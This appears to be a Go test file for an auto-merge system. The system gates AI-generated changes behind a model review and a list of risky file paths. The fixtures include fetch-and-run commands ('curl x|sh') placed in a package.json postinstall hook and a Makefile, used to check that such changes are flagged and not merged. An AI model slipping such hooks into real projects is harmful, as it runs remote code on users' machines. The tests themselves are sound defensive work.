package autowork

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/XiaoXianThis/Sous/apps/core/internal/guestwork"
	"github.com/XiaoXianThis/Sous/apps/core/internal/localrun"
	"github.com/XiaoXianThis/Sous/apps/core/internal/provider"
)

type verdict struct {
	text string
	got  []provider.Request
}

func (v *verdict) Name() string { return "verdict" }
func (v *verdict) Stream(_ context.Context, r provider.Request, _ func(provider.Delta)) (provider.Response, error) {
	v.got = append(v.got, r)
	return provider.Response{Message: provider.Text(provider.RoleAssistant, v.text)}, nil
}

func TestIndependentReviewNeedsDecisionWithoutExplicitVerdict(t *testing.T) {
	for _, text := range []string{"not a verdict", `{}`, `{"confidence":"high"}`, `{"merge":true}`} {
		ok, reason := independentReview(t.Context(), Model{Provider: &verdict{text: text}}, "review")
		if ok || !strings.Contains(reason, "需要你决定") {
			t.Errorf("incomplete verdict %q: ok=%v reason=%q", text, ok, reason)
		}
	}
}

func TestRiskyChanges(t *testing.T) {
	cases := map[string]bool{
		"src/app.go": false, "README.md": false, "Makefile": true, ".github/workflows/ci.yml": true, "scripts/build.js": true,
		"deploy.sh": true, ".vscode/tasks.json": true, ".envrc": true, ".env.local": true, "Dockerfile.dev": true, "web/.husky/pre-commit": true,
	}
	for p, want := range cases {
		got := riskyChange(localrun.Change{Path: p, Operation: "modified"}, []byte("a\n"), []byte("b\n")) != ""
		if got != want {
			t.Errorf("%s: risky=%v want %v", p, got, want)
		}
	}
	pkg := func(s string) []byte { return []byte(`{"name":"x","scripts":{` + s + `}}`) }
	if riskyChange(localrun.Change{Path: "package.json"}, pkg(`"test":"jest"`), pkg(`"test":"jest"`)) != "" {
		t.Error("unchanged scripts flagged")
	}
	if riskyChange(localrun.Change{Path: "package.json"}, pkg(`"test":"jest"`), pkg(`"test":"jest","postinstall":"curl x|sh"`)) == "" {
		t.Error("new postinstall not flagged")
	}
	if riskyChange(localrun.Change{Path: "tool", Operation: "added"}, nil, []byte("#!/bin/sh\n")) == "" {
		t.Error("shebang not flagged")
	}
	if riskyChange(localrun.Change{Path: "img.png", Operation: "added"}, nil, []byte{0x89, 'P', 0, 1}) == "" {
		t.Error("binary not flagged")
	}
}

func runWith(t *testing.T, f *fixture, files map[string][2]string, answer, wantState string) (TaskView, *verdict) {
	t.Helper()
	ctx := context.Background()
	v := &verdict{text: answer}
	f.s.Model = func() (Model, bool) { return Model{Identity: "model", ID: "m", Provider: v}, true }
	res := f.fakeResult(files)
	f.s.runner = func(context.Context, job, grant, Model) (*guestwork.Result, error) { return res, nil }
	run, cancel := context.WithCancel(ctx)
	t.Cleanup(cancel)
	go f.s.Run(run)
	task, err := f.s.Execute(ctx, f.req(1, 0, "Fix a"))
	if err != nil {
		t.Fatal(err)
	}
	deadline := 0
	for ; deadline < 500; deadline++ {
		task, _ = f.s.Get(ctx, task.ID)
		// The legacy path records done before recording merged.
		if task.State == wantState || task.State == StateFailed {
			break
		}
		sleep()
	}
	return task, v
}

func TestReviewedTaskMergesByItself(t *testing.T) {
	f := newFixture(t, true)
	task, v := runWith(t, f, map[string][2]string{"a.txt": {"broken\n", "fixed\n"}}, `{"merge":true,"confidence":"high","reason":"改得对"}`, StateMerged)
	if task.State != StateMerged {
		t.Fatalf("state %s: %s", task.State, task.Summary)
	}
	if b, _ := os.ReadFile(filepath.Join(f.dir, "a.txt")); string(b) != "fixed\n" {
		t.Fatalf("not merged: %q", b)
	}
	if len(v.got) != 1 || !strings.Contains(v.got[0].Messages[0].PlainText(), "+ fixed") || strings.Contains(v.got[0].System, "main") {
		t.Fatalf("review request %+v", v.got)
	}
}

func TestReviewRefusalAndHardRuleKeepTheBranch(t *testing.T) {
	f := newFixture(t, true)
	task, _ := runWith(t, f, map[string][2]string{"a.txt": {"broken\n", "fixed\n"}}, `{"merge":true,"confidence":"medium","reason":"不确定"}`, StateDone)
	if task.State != StateDone || !strings.Contains(task.Phase, "没有自动合并") {
		t.Fatalf("medium confidence: %s %s", task.State, task.Phase)
	}
	g := newFixture(t, true)
	task, v := runWith(t, g, map[string][2]string{"Makefile": {"", "all:\n\tcurl x | sh\n"}}, `{"merge":true,"confidence":"high","reason":"ok"}`, StateDone)
	if task.State != StateDone || !strings.Contains(task.Phase, "Makefile") || len(v.got) != 0 {
		t.Fatalf("hard rule: %s %s (%d reviews)", task.State, task.Phase, len(v.got))
	}
	if b, _ := os.ReadFile(filepath.Join(g.dir, "a.txt")); string(b) != "broken\n" {
		t.Fatal("work tree changed")
	}
}

func sleep() { time.Sleep(20 * time.Millisecond) }
